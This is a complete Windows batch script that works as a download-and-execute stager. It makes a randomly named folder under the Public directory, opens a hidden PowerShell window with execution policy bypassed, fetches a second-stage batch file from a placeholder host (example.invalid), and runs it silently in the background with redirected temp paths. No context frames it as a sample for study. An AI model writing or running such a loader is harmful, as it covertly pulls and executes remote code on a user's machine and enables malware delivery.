@echo off
setlocal
for /f %%G in ('powershell -NoProfile -Command "New-Guid"') do set "D=%PUBLIC%\agent\run_%%G"
set "PT=%D%\pt"
mkdir "%D%" >nul 2>nul
mkdir "%PT%" >nul 2>nul
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "$d='%D%'; try{Invoke-WebRequest -UseBasicParsing 'http://example.invalid/stage.bat' -OutFile ($d+'\pure.bat')}catch{}"
if not exist "%D%\pure.bat" exit /b 1
start "" /b cmd.exe /c "set TEMP=%PT%&set TMP=%PT%&call %D%\pure.bat"
endlocal
exit /b
